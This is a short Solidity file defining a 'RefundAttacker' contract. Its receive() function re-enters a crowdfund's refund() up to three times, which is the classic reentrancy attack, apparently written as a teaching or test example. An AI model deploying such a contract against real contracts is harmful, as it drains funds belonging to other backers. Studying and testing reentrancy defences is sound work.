// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

interface ICrowdfund {
    function contribute() external payable;
    function refund() external;
}

// A greedy backer: when the refund arrives it tries to ask for another one before the first call has finished.
contract RefundAttacker {
    ICrowdfund public immutable target;
    uint256 public reentries;

    constructor(ICrowdfund campaign) {
        target = campaign;
    }

    function back() external payable {
        target.contribute{ value: msg.value }();
    }

    function startRefund() external {
        target.refund();
    }

    receive() external payable {
        if (reentries < 3) {
            reentries++;
            target.refund();
        }
    }
}
